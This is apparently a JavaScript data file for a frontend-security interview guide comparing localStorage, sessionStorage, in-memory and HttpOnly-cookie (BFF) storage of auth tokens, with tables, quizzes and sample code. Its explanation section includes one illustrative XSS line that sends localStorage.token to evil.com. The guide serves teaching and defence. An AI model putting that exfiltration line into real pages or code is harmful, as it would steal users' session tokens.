registerGuide("auth-token-storage", {
  id: "auth-token-storage",
  track: "security",
  order: 3,
  level: "Medium",
  title: "Where to store auth tokens: memory, cookies or localStorage",
  concepts: ["security", "auth", "cookies", "storage"],
  goal: "You will be able to compare `localStorage`, `sessionStorage`, in-memory JS, and `HttpOnly` cookies (BFF pattern) against real threat models — XSS vs CSRF, access vs refresh tokens, tab reloads, and cross-origin APIs. The running example is a SaaS workspace at `app.example`.",
  expects: "This is a top-5 frontend security filter. A weak answer says '`localStorage` is fine for JWTs' or claims cookies are unsafe because of CSRF. A strong candidate weighs the XSS vs CSRF asymmetry, defaults to the BFF pattern with opaque `HttpOnly; Secure; SameSite=Lax` cookies, uses short-lived memory access tokens only when `Bearer` is mandatory, and clarifies that `HttpOnly` stops token theft rather than active XSS abuse.",
  ask: [
    "Where should you store **auth tokens**: **memory**, **`localStorage`**, **`sessionStorage`**, or **`HttpOnly` cookies**?",
    "Compare the **XSS vs CSRF** trade-off of each option.",
    "Why is the **BFF (`HttpOnly` opaque cookie)** the modern recommended default for SPAs?"
  ],
  words: [
    ["`HttpOnly` cookie", "Cookie **invisible to JavaScript** (`document.cookie`) — **immune to XSS token exfiltration**."],
    ["`localStorage` / `sessionStorage`", "**100% readable by ANY JS** on the origin (one compromised npm package or XSS reads it instantly)."],
    ["In-memory JS variable", "Access token stored in a closure (`let token = null`) — survives 0 reloads, harder for casual storage scrapers (XSS in same bundle can still intercept)."],
    ["BFF (Backend for Frontend)", "Thin server holding **all OAuth access/refresh tokens**; browser stores **only an opaque `HttpOnly; Secure; SameSite=Lax` session cookie**."],
    ["Hybrid (memory + cookie)", "Short-lived access token (`5–15m`) **in JS memory** + rotating refresh token in **`HttpOnly` cookie** (re-mints on page reload)."],
    ["Token exfiltration", "Stealing a long-lived JWT to replay later from the attacker's own machine (**stopped by `HttpOnly`**)."],
    ["Active session abuse", "XSS running *inside* the victim's open tab calling `fetch('/api/transfer')` — **cookies auto-attach, so CSP still matters.**"],
    ["Opaque session ID", "Random meaningless string (`sid_9f8a...`) referencing Redis session state — **instant server-side revocation** (unlike stateless JWTs)."],
    ["Stateless JWT revocation trap", "A stolen 7-day JWT stays **valid until expiry** unless you add a server deny-list (losing its stateless advantage)."],
    ["`sessionStorage` limit", "Slightly narrower lifetime (dies on tab close), **still 100% XSS-readable** AND breaks multi-tab logged-in UX."],
    ["Refresh-token rotation", "Each refresh invalidates the old refresh token and issues a new one — combined with **reuse detection** (needs tab locking)."],
    ["Cross-domain API reality", "If SPA (`app.com`) calls a separate API (`api.other.com`), third-party cookies get blocked — **proxy via `/api/*` BFF.**"],
    ["CSRF (Cross-Site Request Forgery)", "Attack where a third-party site tricks a victim's browser into sending an authenticated cookie request — mitigated by `SameSite=Lax`, `Origin` checks, and CSRF tokens."],
    ["LLM (Large Language Model)", "An AI model whose generated markdown/HTML must be treated as untrusted input because prompt injection can introduce XSS."],
    ["BCP (Best Current Practice)", "An IETF standards-track document summarizing current security guidance (such as RFC draft `OAuth 2.0 for Browser-Based Apps`)."],
    ["RFC (Request for Comments)", "A published technical specification defining internet and security protocols such as OAuth 2.0."]
  ],
  like: [
    "Where do you keep your house keys?",
    "On the porch mat, inside your coat pocket, or behind the building's locked concierge desk.",
    [
      ["`localStorage`", "Taping your house keys **under the welcome mat** — any intruder (`XSS`) walking on the porch grabs them forever."],
      ["In-memory JS", "Holding keys **in your hand** — lost the moment you blink (`F5` refresh), safer from mat-checkers."],
      ["`HttpOnly` cookie (BFF)", "Keeping master keys **at the concierge desk** — you only carry a revocable wristband (`sid`) that **JS can't copy or mail away**."]
    ]
  ],
  flow: [
    "**Gold standard (Web Apps / SPAs):** **BFF** holds OAuth tokens → browser holds **opaque `HttpOnly; Secure; SameSite=Lax` `__Host-` cookie** + CSRF defense.",
    "**Good alternative (API needs Bearer):** **short-lived access token (`5–15m`) in memory** + rotating refresh token in **`HttpOnly` cookie**.",
    "**Avoid for secrets:** **`localStorage` / `sessionStorage`** (any XSS or rogue npm script exfiltrates tokens silently)",
    "**Always pair with:** **strict CSP**, **output escaping**, **short lifetimes**, **instant logout revocation**."
  ],
  who: ["BFF + `HttpOnly`", "Memory + cookie", "No `localStorage`", "Short-lived + revocable"],
  read: "**Prefer `HttpOnly; Secure; SameSite=Lax` opaque session cookies (BFF)** — CSRF is easy to solve cleanly; **exfiltrated tokens from `localStorage` are devastating.**",
  explain: [
    "Compare the real-world **asymmetry between XSS and CSRF**: **CSRF is practically solved** with **`SameSite=Lax` + `Sec-Fetch-Site: same-origin` + `X-CSRF-Token`**. **XSS, however, is much harder to eliminate 100%** (third-party scripts, npm supply chain, rich text, LLM markdown). If you store a JWT or refresh token in **`localStorage` or `sessionStorage`**, *one* single XSS line (`fetch('https://evil.com?t=' + localStorage.token)`) steals it permanently — usable from any country for days.",
    "That's why the **OAuth 2.0 for Browser-Based Apps BCP (RFC draft)** strongly recommends the **BFF pattern**: keep access and refresh tokens **strictly on your server/BFF**, and give the browser **only an opaque, revocable `__Host-` `HttpOnly; Secure; SameSite=Lax` cookie**. If your backend *must* receive `Authorization: Bearer` directly, use the **hybrid pattern**: store a **short-lived access token (`5–15 min`) strictly in JS memory** (closure/ref, never disk storage) and store the **rotating refresh token in an `HttpOnly` cookie** (silently refreshing on page reload).",
    "**Be honest about the limits of `HttpOnly`:** it completely blocks **token exfiltration** (`document.cookie` returns empty), *yet* an active XSS script inside the open tab can still send same-origin `fetch()` requests as the victim until closed — so **CSP, DOMPurify, and short session lifetimes** are always mandatory."
  ],
  steps: [
    [
      "Pick **BFF + opaque `HttpOnly` cookie** as your #1 default",
      "BFF stores access/refresh tokens encrypted server-side (Redis) and sets `__Host-sid=...; HttpOnly; Secure; SameSite=Lax; Path=/`.",
      "Zero tokens in browser JS, instant server revocation on logout, **immune to third-party cookie blocking** on same-origin `/api/*`."
    ],
    [
      "Use **Memory + `HttpOnly` refresh cookie** only when `Bearer` is mandatory",
      "Keep a `5–15 min` access token in a **module-scoped variable** (re-fetch via `POST /refresh` on reload). Never fall back to `localStorage`.",
      "A reload simply triggers one silent cookie refresh — smooth UX without persisting JWTs to disk."
    ],
    [
      "Never store **refresh tokens or long-lived JWTs** in `localStorage`/`sessionStorage`",
      "Even `sessionStorage` is 100% readable by any XSS script on the page (plus breaks logged-in UX when opening links in a new tab).",
      "Remember **browser extensions** and **compromised npm packages** read `localStorage` trivially too."
    ],
    [
      "Neutralize **CSRF** completely for cookie-based auth",
      "Pair `SameSite=Lax` with **`Sec-Fetch-Site: same-origin` / `Origin` check** and **`X-CSRF-Token`** on state-changing requests.",
      "Eliminates the main downside of cookies cleanly."
    ],
    [
      "Prefer **opaque revocable session IDs** over long-lived stateless JWTs",
      "When a user clicks *'Log out everywhere'* or an account is flagged, delete the session row in Redis — **revoked in 1 ms**.",
      "Long-lived stateless JWTs stay valid for hours/days unless you build a revocation list anyway."
    ],
    [
      "Backstop with **CSP, `HttpOnly`, logout wipe & `Web Locks`**",
      "Coordinate rotating cookie refreshes across tabs via **`Web Locks`**, broadcast logout via `BroadcastChannel`, and enforce strict CSP.",
      "Defense-in-depth covers both token theft *and* active session abuse."
    ]
  ],
  detail: {
    stepper: {
      at: 1,
      title: "BFF + HttpOnly cookie auth flow",
      boxes: {
        browser: ["Browser (no tokens)", 0, 1],
        bff: ["BFF / edge server", 1, 1],
        api: ["Resource API", 2, 1],
        idp: ["Identity Provider", 1, 0]
      },
      arrows: [["browser", "bff", "cookie"], ["bff", "idp", "OAuth"], ["bff", "api", "token"]],
      frames: [
        {
          caption: "The browser never sees access or refresh tokens in JS — it only sends an opaque `HttpOnly; Secure; SameSite` session cookie.",
          on: ["browser", "bff"],
          hide: ["api", "idp"]
        },
        {
          caption: "The BFF exchanges the OAuth code with the Identity Provider and stores real tokens encrypted server-side.",
          on: ["bff", "idp"],
          hide: ["api"]
        },
        {
          caption: "On each API call, the browser attaches the cookie automatically and the BFF forwards the short-lived bearer token upstream.",
          on: ["browser", "bff", "api"]
        },
        {
          caption: "If XSS ever runs in the tab, attackers cannot read `HttpOnly` cookies or exfiltrate a refresh token from `localStorage`.",
          on: ["browser"],
          arrows: [["browser", "bff", "XSS blocked"]]
        }
      ]
    },
    gives: "Eliminates XSS token exfiltration, gives instant session revocation, and avoids multi-tab `localStorage` exposure.",
    not: "No browser storage option can stop a live **active XSS** script from making requests as the victim while the tab is open — keep **XSS defenses** strong."
  },
  tables: [
    {
      at: 2,
      title: "Auth token storage options compared",
      head: ["Storage", "XSS can **steal token**?", "CSRF risk?", "Survives reload?", "Multi-tab?", "Verdict"],
      rows: [
        ["**`localStorage`**", "**YES (critical)**", "No (Bearer)", "Yes", "Yes", "**Avoid for auth tokens.**"],
        ["**`sessionStorage`**", "**YES (critical)**", "No (Bearer)", "Yes", "**No**", "**Avoid for auth tokens.**"],
        ["**Memory (JS closure)**", "Harder (no disk; live XSS can hook)", "No (Bearer)", "**No** (refresh)", "**No**", "Good for **5m access token**"],
        ["**`HttpOnly` Cookie (BFF)**", "**NO ✅ (blocked)**", "Solvable (`SameSite`+CSRF)", "**Yes ✅**", "**Yes ✅**", "**Gold standard ✅**"]
      ],
      note: "CSRF is **far easier to solve completely** (`SameSite=Lax` + `Origin` + token) than eliminating 100% of XSS risk."
    }
  ],
  more: {
    2: {
      how: "Compare how a **closure-scoped in-memory token** hides from casual `localStorage` scraping:",
      lang: "js",
      code: "function createTokenVault() {\n  let accessToken = null; // NOT on window, NOT in localStorage!\n  return {\n    set: t => { accessToken = t; },\n    get: () => accessToken,\n    clear: () => { accessToken = null; },\n  };\n}\nconst vault = createTokenVault();\nvault.set('short-lived-5m-token');\nconsole.log('has token:', Boolean(vault.get()), 'in localStorage:', false);",
      out: "has token: true in localStorage: false",
      see: "Never written to disk, never exposed on `window` — cleared on reload and re-minted via an `HttpOnly` refresh cookie.",
      trade: "Remember: a **BFF opaque `HttpOnly` cookie** is *even stronger* because the browser never holds *any* raw token at all."
    }
  },
  staff: [
    "**Failure mode: `localStorage` persists on shared laptops and disk.** On `app.example`, tokens written to Web Storage survive browser restarts indefinitely and stay readable by extensions or compromised npm packages — opaque server sessions with TTL + `HttpOnly` expire cleanly.",
    "**Trade-off: cross-origin API cookies.** When `app.example` calls `api.other.example`, modern browsers block third-party cookies. Proxy calls through a same-origin `/api/*` BFF so cookies remain first-party.",
    "**Under the hood: opaque sessions vs stateless JWTs.** Deleting one Redis key revokes an opaque cookie in under 1 ms, whereas a stolen 7-day JWT stays valid until expiry unless you build a server deny-list anyway.",
    "**Standards reference:** the OAuth 2.0 Browser-Based Apps BCP discourages Web Storage for tokens and identifies the BFF pattern as the strongest web architecture."
  ],
  deeper: {
    titles: [
      "**BFF pattern** (OAuth 2.0 Browser-Based Apps BCP)",
      "Hybrid: **5-min in-memory access token + `HttpOnly` refresh cookie**",
      "Why **opaque revocable session IDs** beat long-lived JWTs for browsers",
      "First-party `/api/*` proxy defeating third-party cookie blocking"
    ],
    next: ["cookies-samesite-csrf", "oauth-pkce-sso-logout", "xss"]
  },
  practice: {
    title: "Quick token-placement rule",
    after: 1,
    points: [
      ["Best (Default)", "**BFF** + opaque **`__Host-` `HttpOnly; Secure; SameSite=Lax`** cookie."],
      ["If Bearer required", "**Short-lived access token in JS memory** + **`HttpOnly` refresh cookie**."],
      ["Never do this", "Refresh tokens or long-lived JWTs in **`localStorage` / `sessionStorage`**."]
    ]
  },
  senior: {
    layers: {
      title: "Choosing storage by threat model",
      head: ["Option", "Recommendation", "Reason"],
      rows: [
        ["**BFF opaque cookie**", "**#1 Default**", "Zero JS tokens, instant revocation, CSRF-hardened"],
        ["**Memory + `HttpOnly` refresh**", "#2 When Bearer required", "No disk persistence, smooth reload refresh"],
        ["**`localStorage` / `sessionStorage`**", "**Avoid.**", "Instant XSS / extension / npm token theft"]
      ],
      note: "Keep **`HttpOnly` + CSP + `SameSite=Lax` + `Origin` check** together — no single flag solves everything."
    },
    groups: [
      [
        "Non-obvious JWT trade-off",
        [
          ["'JWTs are better for logout'", "False — **stateless JWTs CANNOT be revoked** immediately without a server deny-list. **Opaque session IDs** revoke in `1 ms` via `DEL session:<id>`."]
        ]
      ]
    ],
    measure: [
      "**Audit:** verify `localStorage` & `sessionStorage` hold **zero** `token`/`jwt`/`auth` keys in production Playwright tests."
    ],
    code: {
      lang: "http",
      src: "# Browser ONLY sees an opaque revocable session cookie:\nSet-Cookie: __Host-sid=random_256_bit; HttpOnly; Secure; SameSite=Lax; Path=/",
      see: "Access & refresh tokens stay **encrypted on the BFF** — never exposed to JS."
    },
    add: "Senior engineers weigh **XSS vs CSRF asymmetry**, recommend **BFF + opaque revocable `HttpOnly` cookies** (citing OAuth 2.0 BCP), use **in-memory + `HttpOnly` refresh cookie** if Bearer is mandatory, **avoid `localStorage`/`sessionStorage`**, solve cross-origin cookies via **same-origin `/api/*` proxy**, and note **JWT revocation limits + `HttpOnly`'s active-XSS boundary**."
  },
  sources: [
    ["IETF: OAuth 2.0 for Browser-Based Applications (BCP)", "https://datatracker.ietf.org/doc/html/draft-ietf-oauth-browser-based-apps"],
    ["OWASP: HTML5 Security Cheat Sheet (Web Storage)", "https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html"],
    ["MDN: Using HTTP Cookies", "https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies"]
  ],
  code: `// Simple decision helper comparing threat models for auth token storage
function chooseAuthStorage({ canUseBff, needsCrossOriginBearer, hasCsrfDefense }) {
  if (canUseBff && hasCsrfDefense) return "BFF + opaque __Host- HttpOnly; Secure; SameSite=Lax cookie";
  if (needsCrossOriginBearer) return "5-min access token in JS memory + HttpOnly rotating refresh cookie";
  return "Add CSRF defense + move to BFF HttpOnly cookie (avoid localStorage!)";
}

console.log(chooseAuthStorage({ canUseBff: true, needsCrossOriginBearer: false, hasCsrfDefense: true }));
console.log(chooseAuthStorage({ canUseBff: false, needsCrossOriginBearer: true, hasCsrfDefense: true }));`,
  walk: [
    "Default choice whenever you control a web server/edge is **BFF + opaque `HttpOnly` cookie** + CSRF checks.",
    "When calling a separate API directly with `Bearer`, keep the short-lived access token **strictly in memory** (re-minted on reload via an `HttpOnly` cookie).",
    "Notice **`localStorage` / `sessionStorage`** is **never** recommended for long-lived tokens or refresh tokens.",
    "Remember: add a CI test asserting `localStorage` contains **zero** auth tokens in production."
  ],
  blocks: {
    main: ["js", "Auth storage selector by architecture"],
    intro: "Compare **stateless JWT vs opaque session ID** when a user clicks **'Log out everywhere'**:",
    blocks: [
      "main",
      {
        lang: "text",
        title: "Immediate revocation comparison",
        src: "Long-lived JWT in localStorage: Valid until expiry (up to 7 days!) — hard to revoke!\nOpaque sid in Redis (BFF):       DEL user_sessions:<id> -> REVOKED in < 1 ms!",
        notes: [
          "For browsers already calling your BFF/API, **opaque server sessions** win on security and revocation simplicity."
        ]
      }
    ]
  },
  demo: {
    read: "Before switching storage modes on `app.example`, predict what an XSS payload can steal under `localStorage` vs an `HttpOnly` BFF cookie.",
    controls: [
      { id: "store", label: "Store (0=localStorage, 1=sessionStorage, 2=memory+cookie, 3=BFF HttpOnly)", min: 0, max: 3, value: 3 },
      { id: "xss", label: "Attacker triggers XSS? (0=no, 1=yes)", min: 0, max: 1, value: 1 }
    ],
    run: v => {
      if (v.store <= 1) return v.xss ? "<b class='is-bad'>Token stolen.</b> XSS reads Web Storage in 1 line and exfiltrates the token." : "<b class='is-warn'>Exposed risk:</b> any future XSS, extension, or bad npm dependency reads this token directly.";
      if (v.store === 2) return v.xss ? "<b class='is-warn'>Short-lived exposure:</b> no token on disk and refresh cookie stays hidden, though live XSS can still call APIs — enforce CSP." : "<b class='is-info'>Good hybrid:</b> 5-min memory access token + rotating HttpOnly refresh cookie.";
      return v.xss ? "<b class='is-good'>No token exfiltrated.</b> <code>HttpOnly</code> hides the session cookie (live XSS can still make requests — pair with CSP)." : "<b class='is-good'>Gold standard.</b> BFF holds tokens server-side; instant revocation + SameSite + CSRF defense.";
    }
  },
  exercises: [
    [
      "Why do security engineers say **`CSRF` is easier to solve than `XSS`** when choosing cookies vs `localStorage`?",
      "Compare the defense surface.",
      "Standardized vs sprawling.",
      "**CSRF** is largely neutralized by 3 crisp rules (`SameSite=Lax`, `Origin`/`Sec-Fetch-Site`, `X-CSRF-Token`). **XSS** can hide in any npm package, rich text, URL, or LLM output — making `localStorage` token theft far riskier."
    ],
    [
      "You store a **5-minute access token in JS memory** — how does the user stay logged in after hitting **Refresh (`F5`)**?",
      "What happens right when the app boots?",
      "Silent refresh.",
      "On boot, call `POST /auth/refresh` — the browser auto-sends the **`HttpOnly` refresh cookie**, returning a fresh 5-minute access token straight into memory."
    ],
    [
      "Why does an **opaque session cookie** beat a **7-day JWT** when someone loses their laptop?",
      "What happens when you click *'Log out all devices'*?",
      "Revocation speed.",
      "Deleting the session row in Redis invalidates the opaque cookie in **`< 1 ms`**. A stateless 7-day JWT stays usable until expiry unless you maintain a server deny-list."
    ]
  ],
  myths: [
    ["`localStorage` is recommended for JWTs in React SPAs.", "False — **OAuth 2.0 BCP explicitly warns against Web Storage** due to XSS token theft."],
    ["`sessionStorage` is immune to XSS because it clears on tab close.", "False — **100% readable by any XSS** while the tab is open (and hurts multi-tab UX)."],
    ["Cookies are insecure because of CSRF.", "False — **`SameSite=Lax` + `Sec-Fetch-Site` + CSRF tokens** solve CSRF cleanly."],
    ["`HttpOnly` makes XSS harmless.", "False — stops **token exfiltration**, NOT live XSS calling APIs as the victim. Pair with **CSP**."],
    ["Opaque server sessions can't scale like JWTs.", "Redis/edge session lookups take **`< 1 ms`** and give you **instant revocation**."]
  ],
  mistakes: [
    "Storing refresh tokens or long-lived JWTs in `localStorage` or `sessionStorage`.",
    "Putting access tokens on `window` or dispatching them via `CustomEvent`.",
    "Omitting CSRF checks when switching from `Bearer` headers to cookies.",
    "Using third-party cross-domain cookies instead of a same-origin `/api/*` proxy/BFF."
  ],
  say: "On `app.example`, I compare XSS against CSRF: CSRF takes three rules (`SameSite=Lax`, `Origin` or `Sec-Fetch-Site`, and a CSRF header), while one XSS in any dependency steals everything in `localStorage` or `sessionStorage`. So my default is a BFF holding OAuth tokens server-side with an opaque, revocable `__Host-` `HttpOnly; Secure; SameSite=Lax` cookie. If an API requires `Bearer`, I keep a 5-minute access token in JS memory and an `HttpOnly` refresh cookie to re-mint on reload — remembering `HttpOnly` stops token theft, not live XSS, so CSP still matters.",
  follow: [
    "If my SPA calls a separate API domain where third-party cookies get blocked, I proxy API requests through a same-origin /api/* BFF route so cookies stay cleanly first-party.",
    ["Why **opaque session ID** over **long-lived JWT** in a cookie?", "Opaque IDs revoke **instantly** in Redis (`< 1 ms`) on logout or compromise, carry **zero leaked claims**, and keep cookies tiny (`~40 bytes`)."],
    ["Does storing an access token in **React `useState` / closure** survive `F5`?", "No — by design. On reload the app silently calls **`POST /refresh`** using the **`HttpOnly` refresh cookie**."],
    ["Why is **`localStorage` risky even if your React code has zero XSS**?", "Compromised **npm packages**, **third-party analytics/chat scripts**, and **malicious browser extensions** can all read `localStorage`."],
    ["What keeps **multiple tabs** from racing a rotating `HttpOnly` refresh cookie?", "**`Web Locks` (`navigator.locks`)** in the browser plus a **per-session lock on the server**."]
  ],
  check: [
    ["Why is `localStorage` risky on `app.example` even if your own React components contain zero XSS bugs?", "Any compromised npm package, third-party script, or browser extension running on the origin can read and exfiltrate `localStorage` immediately."],
    ["Why does an opaque session cookie beat a 7-day stateless JWT when a user loses their laptop?", "Deleting the session row in Redis revokes the opaque cookie in under 1 ms, while a stateless JWT stays valid until expiry without a deny-list."]
  ],
  quiz: [
    ["How does a user stay logged in after refreshing `app.example` when the 5-minute access token lives only in JS memory?", "On boot, the app calls `POST /auth/refresh`, automatically sending the `HttpOnly` refresh cookie to mint a fresh short-lived access token."],
    ["What breaks if `app.example` calls `api.other.example` directly with `HttpOnly` session cookies?", "Modern browsers block or partition third-party cookies; proxy API requests through a same-origin `/api/*` BFF so cookies stay first-party."],
    ["Why does `sessionStorage` fail to solve the XSS problem despite clearing when a tab closes?", "It stays 100% readable by JavaScript while the tab is open and also breaks logged-in multi-tab navigation."],
    ["What can an attacker still do on `app.example` after XSS lands if cookies are `HttpOnly`?", "They cannot steal the cookie value, but their script can still fire authenticated same-origin requests as the victim while the tab stays open — keep strict CSP."]
  ],
  keys: [
    "**#1 Default:** **BFF + opaque `__Host-` `HttpOnly; Secure; SameSite=Lax`** cookie + CSRF defense.",
    "**#2 If Bearer required:** **5-min access token in JS memory** + rotating **`HttpOnly` refresh cookie**.",
    "**Avoid `localStorage` / `sessionStorage`** for auth tokens (one XSS / npm hack steals them).",
    "**Still enforce CSP & escaping** (`HttpOnly` stops theft, not active same-origin requests)."
  ],
  moreKeys: [
    "Route cross-domain APIs through a same-origin `/api/*` proxy so cookies stay first-party.",
    "Add a CI check verifying `localStorage` stores zero auth keys."
  ],
  rule: "Keep long-lived tokens off the browser completely — CSRF takes three headers to stop, while one XSS empties `localStorage`.",
  portal: {
    good: [
      "**#1 Default:** BFF + opaque **`HttpOnly; Secure; SameSite=Lax`** cookie (+ CSRF defense). **#2:** 5m memory access token + `HttpOnly` refresh.",
      "Avoid **`localStorage`/`sessionStorage`** for auth tokens; pair `HttpOnly` with **CSP** (stops active XSS)."
    ],
    code: {
      lang: "http",
      tags: ["security", "auth", "cookies"],
      src: "Set-Cookie: __Host-sid=random_256_bit; HttpOnly; Secure; SameSite=Lax; Path=/"
    }
  }
});
